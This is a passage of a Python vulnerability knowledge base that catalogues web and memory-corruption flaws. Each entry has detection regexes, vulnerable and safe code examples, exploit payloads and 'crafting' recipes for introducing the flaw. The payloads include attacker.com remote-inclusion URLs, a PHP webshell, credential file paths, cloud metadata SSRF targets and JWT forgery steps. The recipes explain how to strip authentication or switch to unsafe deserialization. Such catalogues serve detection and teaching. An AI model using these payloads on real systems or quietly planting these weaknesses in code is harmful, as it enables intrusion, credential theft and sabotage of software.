            id="second_order_injection",
            name="Second-Order Injection",
            category=VulnCategory.INJECTION,
            description="Second-order injection enables delayed privileged backend execution.",
            severity="high",
            cwe="CWE-99",
            tags=["second_order", "stored", "injection", "delayed", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Stored data used in later queries",
                    description="Data stored from one request used unsafely in another",
                    languages=["python", "javascript", "php", "java"],
                    pattern=r"(SELECT.*FROM.*WHERE.*=.*result|fetch.*then.*execute)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Stored payload execution",
                    description="Inject payload that executes when stored data is used later",
                    payloads=["<script>steal_cookies()</script>", "'; DROP TABLE--", "{{7*7}}"],
                    tools=["manual", "burp"],
                    prerequisites=["Find stored data usage point", "Identify second execution context"],
                    impact="Delayed execution in different context",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("xss", "enables", "Stored XSS via second-order injection", "Persistent client attacks"),
                ChainLink("sql_injection", "enables", "Stored SQLi via second-order", "Delayed database compromise"),
            ],
        ))

    def _add_deserialization_vulns(self):
        """Add deserialization vulnerabilities."""

        self._add(Vulnerability(
            id="unsafe_deserialization",
            name="Unsafe Deserialization",
            category=VulnCategory.DESERIALIZATION,
            description="Unsafe deserialization enables remote execution within privileged application processes.",
            severity="critical",
            cwe="CWE-502",
            tags=["deserialization", "pickle", "java", "php", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Pickle/Java deserialization of user input",
                    description="Deserializing user-controlled data with unsafe deserializers",
                    languages=["python", "java", "php"],
                    pattern=r"(pickle\.loads|yaml\.load|ObjectInputStream|unserialize)\s*\(.*request",
                    vulnerable_example="""
import pickle
from flask import request

@app.route('/load', methods=['POST'])
def load_data():
    data = request.data
    obj = pickle.loads(data)  # Unsafe deserialization!
    return str(obj)
""",
                    safe_example="""
import json
from flask import request

@app.route('/load', methods=['POST'])
def load_data():
    data = request.data
    obj = json.loads(data)  # Safe: JSON only
    return str(obj)
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Python pickle RCE",
                    description="Craft malicious pickle payload for code execution",
                    payloads=[
                        # Malicious pickle that executes os.system('id')
                        "gASVTwAAAAAAAAB9lIwEb3MK... (base64 encoded payload)",
                    ],
                    tools=["ysoserial", "pickle-exploit", "manual"],
                    prerequisites=["Identify deserialization point", "Determine serialization format"],
                    impact="Arbitrary code execution",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Java deserialization RCE",
                    description="Exploit Java deserialization gadgets",
                    payloads=["ysoserial payloads: CommonsCollections, Spring, etc."],
                    tools=["ysoserial", "marshalsec"],
                    prerequisites=["Java app", "Gadget chain available on classpath"],
                    impact="Arbitrary code execution",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="PHP object injection",
                    description="Exploit PHP __wakeup/__destruct magic methods",
                    payloads=["O:8:\"Exploit\":1:{s:4:\"cmd\";s:2:\"id\";}"],
                    tools=["manual", "phpggc"],
                    prerequisites=["PHP app", "Gadget class available"],
                    impact="Code execution, file operations",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Use pickle instead of JSON",
                    description="Replace safe serialization with pickle",
                    introduction_patterns=[
                        "Use pickle.loads() instead of json.loads()",
                        "Use yaml.load() instead of yaml.safe_load()",
                        "Use ObjectInputStream for Java deserialization",
                    ],
                    conditions=["Deserialization endpoint exists", "User input reaches deserializer"],
                ),
            ],
            chain_links=[
                ChainLink("rce", "enables", "Deserialization directly leads to RCE", "Server compromise"),
                ChainLink("ssrf", "enables", "Deserialization can trigger SSRF via __reduce__", "Internal pivot"),
            ],
        ))

        # Deserialization Gadget Chains
        self._add(Vulnerability(
            id="gadget_chains",
            name="Deserialization Gadget Chains",
            category=VulnCategory.DESERIALIZATION,
            description="Deserialization gadget chains enable privileged remote code execution.",
            severity="critical",
            cwe="CWE-502",
            tags=["gadget", "chain", "deserialization", "ysoserial", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Gadget libraries on classpath",
                    description="Presence of known gadget chain libraries",
                    languages=["java"],
                    pattern=r"(commons-collections|commons-beanutils|spring-core|xalan)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="CommonsCollections gadget chain",
                    description="Use CommonsCollections for Java deserialization RCE",
                    payloads=["ysoserial -g CommonsCollections1 'cmd'"],
                    tools=["ysoserial"],
                    prerequisites=["CommonsCollections on classpath", "Deserialization endpoint"],
                    impact="Arbitrary code execution",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Include vulnerable dependency",
                    description="Add libraries with known gadget chains to classpath",
                    introduction_patterns=[
                        "Add commons-collections 3.x to dependencies",
                        "Include spring-core with exploitable classes",
                    ],
                    conditions=["Build system allows dependency addition"],
                ),
            ],
            chain_links=[
                ChainLink("unsafe_deserialization", "prerequisite", "Needs deserialization entry point", "RCE via gadgets"),
            ],
        ))

    def _add_file_system_vulns(self):
        """Add file system vulnerabilities."""

        # Path Traversal
        self._add(Vulnerability(
            id="path_traversal",
            name="Path Traversal",
            category=VulnCategory.FILE_SYSTEM,
            description="Path traversal enables unauthorized access to critical server files.",
            severity="high",
            cwe="CWE-22",
            tags=["path_traversal", "directory", "file", "high"],
            detection_patterns=[
                VulnPattern(
                    name="User input in file paths",
                    description="User-controlled input used in file path construction",
                    languages=["python", "javascript", "php", "java"],
                    pattern=r"(open|readFile|send_file|include|require)\s*\(.*request\.|.*params",
                    vulnerable_example="""
@app.route('/download')
def download():
    filename = request.args.get('file')
    path = os.path.join('/app/files', filename)
    return send_file(path)  # Path traversal!
""",
                    safe_example="""
@app.route('/download')
def download():
    filename = request.args.get('file')
    # Validate: no .., no absolute paths
    safe_name = os.path.basename(filename)
    path = os.path.join('/app/files', safe_name)
    if not os.path.realpath(path).startswith('/app/files'):
        abort(403)
    return send_file(path)
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Directory traversal file read",
                    description="Read arbitrary files via path traversal",
                    payloads=[
                        "../../../etc/passwd",
                        "....//....//....//etc/passwd",
                        "..%2f..%2f..%2fetc%2fpasswd",
                        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                    ],
                    tools=["manual", "burp", "ffuf"],
                    prerequisites=["File endpoint found", "Determine base directory"],
                    impact="Read arbitrary files: credentials, configs, source code",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Remove path validation",
                    description="Remove or weaken path validation checks",
                    introduction_patterns=[
                        "Use os.path.join without basename()",
                        "Skip realpath() check",
                        "Allow absolute paths in file parameters",
                    ],
                    conditions=["File access endpoint exists"],
                ),
            ],
            chain_links=[
                ChainLink("file_read", "enables", "Path traversal is a form of file read", "Credential theft"),
                ChainLink("lfi", "enables", "Path traversal can lead to local file inclusion", "Code execution"),
                ChainLink("arbitrary_write", "enables", "Write traversal can overwrite files", "Persistence"),
            ],
        ))

        # Arbitrary File Read
        self._add(Vulnerability(
            id="file_read",
            name="Arbitrary File Read",
            category=VulnCategory.FILE_SYSTEM,
            description="Arbitrary file read exposes server credentials and confidential infrastructure secrets.",
            severity="high",
            cwe="CWE-22",
            tags=["file_read", "lfi", "credential", "high"],
            detection_patterns=[
                VulnPattern(
                    name="File read with user-controlled path",
                    description="File reading operations with user-controlled paths",
                    languages=["python", "javascript", "php"],
                    pattern=r"(open|read|readFile|file_get_contents)\s*\(.*request",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Read sensitive files",
                    description="Read configuration, credentials, and source code",
                    payloads=[
                        "/etc/passwd", "/etc/shadow",
                        "/app/.env", "/app/config.py",
                        "/proc/self/environ", "/proc/self/cmdline",
                        "~/.ssh/id_rsa", "~/.aws/credentials",
                    ],
                    tools=["manual", "curl"],
                    prerequisites=["File read capability found"],
                    impact="Credential theft, source code disclosure",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("path_traversal", "related_to", "Common vector for file read", "Credential access"),
                ChainLink("auth_bypass", "enables", "Read config files to find credentials", "Auth bypass"),
            ],
        ))

        # Local File Inclusion
        self._add(Vulnerability(
            id="lfi",
            name="Local File Inclusion",
            category=VulnCategory.FILE_SYSTEM,
            description="Local file inclusion enables execution of attacker-controlled server-side content.",
            severity="critical",
            cwe="CWE-98",
            tags=["lfi", "include", "require", "rce", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="File inclusion with user input",
                    description="Include/require statements with user-controlled paths",
                    languages=["php"],
                    pattern=r"(include|require|include_once|require_once)\s*[\(\s].*\\$|.*request",
                    vulnerable_example="""
<?php
$page = $_GET['page'];
include($page . '.php');  // LFI!
?>
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="LFI to RCE via log poisoning",
                    description="Include log files with injected PHP code",
                    payloads=[
                        "/var/log/apache2/access.log",
                        "/var/log/nginx/access.log",
                        "php://input",
                        "data://text/plain,<?php system('id'); ?>",
                        "expect://id",
                    ],
                    tools=["manual", "burp"],
                    prerequisites=["LFI found", "Log file accessible", "PHP code in logs"],
                    impact="Remote code execution",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="LFI via PHP wrappers",
                    description="Use PHP wrappers for code execution",
                    payloads=[
                        "php://filter/convert.base64-encode/resource=index.php",
                        "php://input with POST data",
                        "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==",
                    ],
                    tools=["manual"],
                    prerequisites=["allow_url_include enabled"],
                    impact="Code execution",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "LFI can escalate to RCE", "Server compromise"),
                ChainLink("file_read", "related_to", "LFI includes file read capability", "Info disclosure"),
            ],
        ))

        # Remote File Inclusion
        self._add(Vulnerability(
            id="rfi",
            name="Remote File Inclusion",
            category=VulnCategory.FILE_SYSTEM,
            description="Remote file inclusion enables arbitrary remote code execution.",
            severity="critical",
            cwe="CWE-98",
            tags=["rfi", "include", "remote", "rce", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Remote file inclusion",
                    description="Include statements that accept remote URLs",
                    languages=["php"],
                    pattern=r"(include|require)\s*[\(\s].*http|.*\\$.*url",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Remote malicious file inclusion",
                    description="Host and include malicious PHP file",
                    payloads=[
                        "http://attacker.com/shell.txt?cmd=id",
                        "https://attacker.com/evil.php",
                    ],
                    tools=["manual"],
                    prerequisites=["allow_url_include=On", "External network access"],
                    impact="Remote code execution",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "RFI directly leads to RCE", "Server compromise"),
            ],
        ))

        # Arbitrary File Write
        self._add(Vulnerability(
            id="arbitrary_write",
            name="Arbitrary File Write",
            category=VulnCategory.FILE_SYSTEM,
            description="Arbitrary file write enables persistent server-side code execution.",
            severity="critical",
            cwe="CWE-73",
            tags=["file_write", "upload", "persistence", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="File write with user input",
                    description="File write operations with user-controlled paths/content",
                    languages=["python", "javascript", "php"],
                    pattern=r"(open.*'w'|writeFile|file_put_contents|fwrite)\s*\(.*request",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Write webshell",
                    description="Write a PHP/Python webshell to web-accessible directory",
                    payloads=["<?php system($_GET['cmd']); ?>", "import os; os.system('id')"],
                    tools=["manual", "burp"],
                    prerequisites=["Write capability", "Web directory writable", "Know web root"],
                    impact="Persistent code execution",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Overwrite configuration",
                    description="Overwrite config files to change application behavior",
                    payloads=["Write malicious .env, config.py, settings.py"],
                    tools=["manual"],
                    prerequisites=["Config file writable"],
                    impact="Application behavior modification",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "File write can deploy webshell", "Persistent RCE"),
                ChainLink("path_traversal", "related_to", "Write traversal for arbitrary write", "Persistence"),
            ],
        ))

        # Unsafe Archive Extraction
        self._add(Vulnerability(
            id="zip_slip",
            name="Unsafe Archive Extraction (Zip Slip)",
            category=VulnCategory.FILE_SYSTEM,
            description="Unsafe archive extraction enables arbitrary filesystem modification.",
            severity="high",
            cwe="CWE-22",
            tags=["zip_slip", "archive", "extraction", "path_traversal", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Archive extraction without path validation",
                    description="Extracting archives without validating entry paths",
                    languages=["python", "java", "javascript"],
                    pattern=r"(extractall|ZipFile|tarfile).*extract",
                    vulnerable_example="""
import zipfile
from flask import request

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['archive']
    with zipfile.ZipFile(file) as zf:
        zf.extractall('/app/uploads')  # Zip slip!
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Zip slip path traversal",
                    description="Create archive with ../ paths to write outside target directory",
                    payloads=["Archive with entry: ../../../etc/cron.d/evil"],
                    tools=["manual", "custom script"],
                    prerequisites=["Archive upload endpoint", "Extraction without validation"],
                    impact="Arbitrary file write outside intended directory",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("arbitrary_write", "enables", "Zip slip writes arbitrary files", "Webshell deployment"),
                ChainLink("rce", "enables", "Write to startup scripts for RCE", "Code execution"),
            ],
        ))

    def _add_network_vulns(self):
        """Add network and SSRF vulnerabilities."""

        # SSRF
        self._add(Vulnerability(
            id="ssrf",
            name="Server-Side Request Forgery",
            category=VulnCategory.NETWORK,
            description="SSRF enables access to internal infrastructure and privileged services.",
            severity="high",
            cwe="CWE-918",
            tags=["ssrf", "network", "internal", "cloud", "high"],
            detection_patterns=[
                VulnPattern(
                    name="User-controlled URL in server request",
                    description="Server makes HTTP requests to user-controlled URLs",
                    languages=["python", "javascript", "java", "ruby", "php"],
                    pattern=r"(requests\.get|fetch|http\.get|urllib|curl|HttpClient)\s*\(.*request\.|.*url",
                    vulnerable_example="""
import requests
from flask import request

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    resp = requests.get(url)  # SSRF!
    return resp.text
""",
                    safe_example="""
import requests
from flask import request
from urllib.parse import urlparse

ALLOWED_SCHEMES = {'http', 'https'}
ALLOWED_HOSTS = {'api.example.com'}

@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    parsed = urlparse(url)
    if parsed.scheme not in ALLOWED_SCHEMES:
        abort(400)
    if parsed.hostname not in ALLOWED_HOSTS:
        abort(403)
    resp = requests.get(url)
    return resp.text
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Cloud metadata endpoint access",
                    description="Access cloud provider metadata for credential theft",
                    payloads=[
                        "http://169.254.169.254/latest/meta-data/",
                        "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
                        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                    ],
                    tools=["curl", "manual", "gopherus"],
                    prerequisites=["SSRF found", "Cloud environment"],
                    impact="Cloud credential theft, infrastructure compromise",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Internal service access",
                    description="Access internal services not exposed to internet",
                    payloads=[
                        "http://localhost:8080/admin",
                        "http://127.0.0.1:6379/ (Redis)",
                        "http://10.0.0.1:9200/ (Elasticsearch)",
                        "http://192.168.1.1/admin",
                    ],
                    tools=["curl", "gopherus", "manual"],
                    prerequisites=["SSRF found", "Internal network knowledge"],
                    impact="Internal service compromise",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Protocol-based SSRF",
                    description="Use non-HTTP protocols for exploitation",
                    payloads=[
                        "file:///etc/passwd",
                        "gopher://127.0.0.1:6379/_FLUSHALL",
                        "dict://127.0.0.1:6379/info",
                    ],
                    tools=["gopherus"],
                    prerequisites=["Multiple protocols supported"],
                    impact="Service manipulation, data access",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Add URL fetching without validation",
                    description="Add server-side URL fetching without proper validation",
                    introduction_patterns=[
                        "Use requests.get(user_url) without allowlist",
                        "Skip hostname validation",
                        "Allow file:// and other protocols",
                    ],
                    conditions=["Server-side request capability exists"],
                ),
            ],
            chain_links=[
                ChainLink("cloud_metadata", "enables", "SSRF accesses cloud metadata", "Credential theft"),
                ChainLink("internal_scan", "enables", "SSRF scans internal network", "Lateral movement"),
                ChainLink("rce", "enables", "SSRF reaches internal RCE endpoints", "Server compromise"),
            ],
        ))

        # Request Smuggling
        self._add(Vulnerability(
            id="request_smuggling",
            name="HTTP Request Smuggling",
            category=VulnCategory.NETWORK,
            description="Request smuggling enables unauthorized backend request execution.",
            severity="high",
            cwe="CWE-444",
            tags=["request_smuggling", "http", "desync", "high"],
            detection_patterns=[
                VulnPattern(
                    name="CL.TE or TE.CL desync potential",
                    description="Frontend and backend parse Content-Length/Transfer-Encoding differently",
                    languages=[],
                    pattern=r"(Content-Length|Transfer-Encoding).*proxy",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="CL.TE request smuggling",
                    description="Exploit Content-Length vs Transfer-Encoding mismatch",
                    payloads=[
                        "POST / HTTP/1.1\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG",
                    ],
                    tools=["smuggler.py", "manual", "burp"],
                    prerequisites=["Reverse proxy in front", "Parsing difference exists"],
                    impact="Request hijacking, cache poisoning, auth bypass",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("cache_poisoning", "enables", "Smuggled requests poison cache", "Persistent attack"),
                ChainLink("auth_bypass", "enables", "Smuggle requests to bypass auth", "Unauthorized access"),
            ],
        ))

        # Web Cache Poisoning
        self._add(Vulnerability(
            id="cache_poisoning",
            name="Web Cache Poisoning",
            category=VulnCategory.NETWORK,
            description="Web cache poisoning enables persistent malicious content delivery.",
            severity="medium",
            cwe="CWE-444",
            tags=["cache", "poisoning", "cdn", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Unkeyed input in cached responses",
                    description="Headers or parameters that affect response but aren't cache keys",
                    languages=[],
                    pattern=r"(X-Forwarded-Host|X-Forwarded-Server|CF-Connecting-IP)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Cache poisoning via unkeyed header",
                    description="Poison cache using headers not included in cache key",
                    payloads=["X-Forwarded-Host: evil.com", "X-Forwarded-Server: evil.com"],
                    tools=["custom script", "burp"],
                    prerequisites=["CDN/cache in use", "Unkeyed header found"],
                    impact="Persistent malicious content delivery to all users",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("xss", "enables", "Poisoned cache delivers XSS to all users", "Mass client attacks"),
                ChainLink("request_smuggling", "prerequisite", "Smuggling can help poison cache", "Sustained poisoning"),
            ],
        ))

    def _add_auth_vulns(self):
        """Add authentication and authorization vulnerabilities."""

        # Authentication Bypass
        self._add(Vulnerability(
            id="auth_bypass",
            name="Authentication Bypass",
            category=VulnCategory.AUTHENTICATION,
            description="Authentication middleware bypass enables unauthorized administrative access.",
            severity="critical",
            cwe="CWE-287",
            tags=["auth_bypass", "authentication", "bypass", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Missing auth on sensitive endpoints",
                    description="Endpoints that should require auth but don't",
                    languages=["python", "javascript", "java"],
                    pattern=r"@(app\.route|router\.(get|post)).*\n(?!.*@(login_required|require_auth|authenticated))",
                ),
                VulnPattern(
                    name="Weak auth logic",
                    description="Authentication checks that can be bypassed",
                    languages=["python", "javascript"],
                    pattern=r"(if.*==.*password|if.*token.*==|if.*auth.*check)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Direct access to unauthenticated endpoints",
                    description="Access sensitive endpoints without authentication",
                    payloads=["Directly call /admin, /api/internal, /debug endpoints"],
                    tools=["curl", "ffuf", "manual"],
                    prerequisites=["Endpoint discovery"],
                    impact="Unauthorized access to admin functionality",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="JWT algorithm confusion",
                    description="Bypass JWT auth by changing algorithm",
                    payloads=[
                        "Change alg from RS256 to HS256, sign with public key",
                        "Set alg to 'none' to bypass signature check",
                    ],
                    tools=["jwt_tool", "manual"],
                    prerequisites=["JWT-based auth", "Algorithm not pinned"],
                    impact="Complete auth bypass",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Remove auth decorator from endpoint",
                    description="Remove authentication requirement from sensitive endpoint",
                    introduction_patterns=[
                        "Remove @login_required decorator",
                        "Add endpoint to auth whitelist",
                        "Use optional auth that defaults to admin",
                    ],
                    conditions=["Auth middleware exists", "Sensitive endpoint identified"],
                ),
            ],
            chain_links=[
                ChainLink("rce", "enables", "Auth bypass reaches RCE endpoints", "Server compromise"),
                ChainLink("priv_esc", "enables", "Auth bypass escalates privileges", "Admin access"),
                ChainLink("sql_injection", "enables", "SQLi can bypass auth", "Account takeover"),
            ],
        ))

        # Session Fixation
        self._add(Vulnerability(
            id="session_fixation",
            name="Session Fixation",
            category=VulnCategory.AUTHENTICATION,
            description="Session fixation enables persistent unauthorized authenticated access.",
            severity="medium",
            cwe="CWE-384",
            tags=["session", "fixation", "hijack", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Session not regenerated after login",
                    description="Session ID not changed after successful authentication",
                    languages=["python", "javascript", "php", "java"],
                    pattern=r"(session\.regenerate|new_session|session_id.*=)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Force victim to use attacker's session",
                    description="Set session ID in victim's browser, wait for them to login",
                    payloads=["Set-Cookie: sessionid=ATTACKER_CONTROLLED"],
                    tools=["manual", "burp"],
                    prerequisites=["Session not regenerated on login"],
                    impact="Persistent authenticated access as victim",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("session_hijack", "related_to", "Related session security issue", "Account takeover"),
            ],
        ))

        # OAuth Validation Flaws
        self._add(Vulnerability(
            id="oauth_flaws",
            name="OAuth Validation Flaws",
            category=VulnCategory.AUTHENTICATION,
            description="OAuth redirect validation flaws enable authorization code interception.",
            severity="high",
            cwe="CWE-287",
            tags=["oauth", "redirect", "token", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Open redirect in OAuth flow",
                    description="OAuth redirect_uri not properly validated",
                    languages=["python", "javascript"],
                    pattern=r"(redirect_uri|callback).*request\.(args|query)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Authorization code interception",
                    description="Intercept OAuth authorization code via open redirect",
                    payloads=[
                        "redirect_uri=https://evil.com/collect",
                        "redirect_uri=https://target.com/redirect?next=https://evil.com",
                    ],
                    tools=["manual", "burp"],
                    prerequisites=["OAuth flow identified", "Redirect validation weak"],
                    impact="Account takeover via stolen auth code",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("account_takeover", "enables", "OAuth flaws lead to account takeover", "Full access"),
            ],
        ))

        # MFA Bypass
        self._add(Vulnerability(
            id="mfa_bypass",
            name="MFA Bypass",
            category=VulnCategory.AUTHENTICATION,
            description="Improper MFA verification allows attackers to bypass authentication.",
            severity="high",
            cwe="CWE-287",
            tags=["mfa", "2fa", "bypass", "high"],
            detection_patterns=[
                VulnPattern(
                    name="MFA check can be skipped",
                    description="MFA verification can be bypassed via parameter manipulation",
                    languages=["python", "javascript"],
                    pattern=r"(mfa|2fa|otp|totp).*验证|verify",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="MFA parameter manipulation",
                    description="Bypass MFA via parameter tampering",
                    payloads=[
                        '{"mfa_verified": true}',
                        "Add ?mfa=1 to URL",
                        "Skip MFA step by directly calling post-MFA endpoint",
                    ],
                    tools=["burp", "manual"],
                    prerequisites=["MFA implementation found"],
                    impact="Complete authentication bypass",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="MFA code brute force",
                    description="Brute force TOTP/OTP codes",
                    payloads=["Try all 000000-999999 codes"],
                    tools=["hydra", "custom script"],
                    prerequisites=["No rate limiting on MFA", "6-digit code"],
                    impact="MFA bypass",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("account_takeover", "enables", "MFA bypass leads to full account access", "Account takeover"),
            ],
        ))

    def _add_cryptography_vulns(self):
        """Add cryptography vulnerabilities."""

        # JWT Vulnerabilities
        self._add(Vulnerability(
            id="jwt_flaws",
            name="JWT Signature Validation Flaws",
            category=VulnCategory.CRYPTOGRAPHY,
            description="JWT signature validation flaws enable privileged token forgery.",
            severity="high",
            cwe="CWE-347",
            tags=["jwt", "token", "signature", "forgery", "high"],
            detection_patterns=[
                VulnPattern(
                    name="JWT with weak or no validation",
                    description="JWT tokens accepted without proper signature verification",
                    languages=["python", "javascript", "java"],
                    pattern=r"(jwt\.decode|jwt\.verify|JsonWebToken).*(verify=False|algorithms.*none)",
                    vulnerable_example="""
import jwt

@app.route('/api/data')
def get_data():
    token = request.headers.get('Authorization')
    # Vulnerable: doesn't verify signature properly
    payload = jwt.decode(token, options={"verify_signature": False})
    return jsonify(payload)
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="JWT algorithm confusion (RS256 to HS256)",
                    description="Change JWT algorithm to exploit key type confusion",
                    payloads=[
                        "1. Get public key from /jwks.json or well-known endpoint",
                        "2. Create JWT with alg: HS256",
                        "3. Sign with public key as HMAC secret",
                        "4. Send forged token",
                    ],
                    tools=["jwt_tool", "manual"],
                    prerequisites=["JWT auth in use", "RS256 algorithm", "Public key accessible"],
                    impact="Complete auth bypass, admin token forgery",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="JWT 'none' algorithm",
                    description="Set algorithm to 'none' to bypass signature check",
                    payloads=[
                        "Header: {\"alg\": \"none\", \"typ\": \"JWT\"}",
                        "Payload: {\"sub\": \"admin\", \"role\": \"admin\"}",
                        "Signature: (empty)",
                    ],
                    tools=["jwt_tool", "manual"],
                    prerequisites=["Library accepts 'none' algorithm"],
                    impact="Token forgery",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="JWT secret brute force",
                    description="Brute force weak JWT signing secret",
                    payloads=["Use wordlist to brute force HMAC secret"],
                    tools=["jwt_tool", "hashcat"],
                    prerequisites=["HS256 algorithm", "Weak secret"],
                    impact="Token forgery",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Disable JWT signature verification",
                    description="Configure JWT library to skip signature check",
                    introduction_patterns=[
                        "Use verify=False in jwt.decode()",
                        "Set algorithms=['none'] in verification",
                        "Skip token validation entirely",
                    ],
                    conditions=["JWT auth in use"],
                ),
            ],
            chain_links=[
                ChainLink("auth_bypass", "enables", "JWT forgery bypasses authentication", "Admin access"),
                ChainLink("priv_esc", "enables", "Forge token with elevated roles", "Privilege escalation"),
            ],
        ))

        # Weak Random
        self._add(Vulnerability(
            id="weak_random",
            name="Weak Random Number Generation",
            category=VulnCategory.CRYPTOGRAPHY,
            description="Weak random number generation enables prediction of security tokens.",
            severity="medium",
            cwe="CWE-330",
            tags=["random", "predictable", "token", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Use of weak random functions",
                    description="Security tokens generated with predictable random",
                    languages=["python", "javascript", "java", "php"],
                    pattern=r"(random\.rand|Math\.random|mt_rand|rand\(\)).*(token|secret|session|password)",
                    vulnerable_example="""
import random

def generate_token():
    return str(random.randint(100000, 999999))  # Predictable!
""",
                    safe_example="""
import secrets

def generate_token():
    return secrets.token_urlsafe(32)  # Cryptographically secure
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Predict session tokens",
                    description="Predict security tokens from weak RNG output",
                    payloads=["Collect multiple tokens, analyze pattern, predict next"],
                    tools=["custom script"],
                    prerequisites=["Multiple token samples", "Weak RNG confirmed"],
                    impact="Session hijacking, token prediction",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("session_hijack", "enables", "Predictable sessions enable hijacking", "Account takeover"),
            ],
        ))

    def _add_memory_corruption_vulns(self):
        """Add memory corruption vulnerabilities."""

        # Buffer Overflow
        self._add(Vulnerability(
            id="buffer_overflow",
            name="Buffer Overflow",
            category=VulnCategory.MEMORY_CORRUPTION,
            description="Buffer overflow enables control-flow hijacking and server compromise.",
            severity="critical",
            cwe="CWE-120",
            tags=["buffer_overflow", "memory", "c", "c++", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Unbounded copy to fixed buffer",
                    description="Copy operations without bounds checking",
                    languages=["c", "c++"],
                    pattern=r"(strcpy|strcat|sprintf|vsprintf|gets)\s*\(",
                    vulnerable_example="""
void handle_input(char *input) {
    char buffer[64];
    strcpy(buffer, input);  // Buffer overflow!
    process(buffer);
}
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Stack-based buffer overflow",
                    description="Overflow stack buffer to hijack control flow",
                    payloads=[
                        "Padding + return address overwrite + shellcode",
                        "ROP chain construction",
                    ],
                    tools=["ghidra", "gdb", "pwntools", "radare2"],
                    prerequisites=["Controlled input to vulnerable function", "Memory layout knowledge"],
                    impact="Arbitrary code execution",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "Buffer overflow leads to RCE", "Code execution"),
                ChainLink("priv_esc", "enables", "Overflow in privileged process", "Root access"),
            ],
        ))

        # Use-After-Free
        self._add(Vulnerability(
            id="use_after_free",
            name="Use-After-Free",
            category=VulnCategory.MEMORY_CORRUPTION,
            description="Use-after-free enables memory corruption and potential remote code execution.",
            severity="critical",
            cwe="CWE-416",
            tags=["uaf", "memory", "free", "heap", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Access after free",
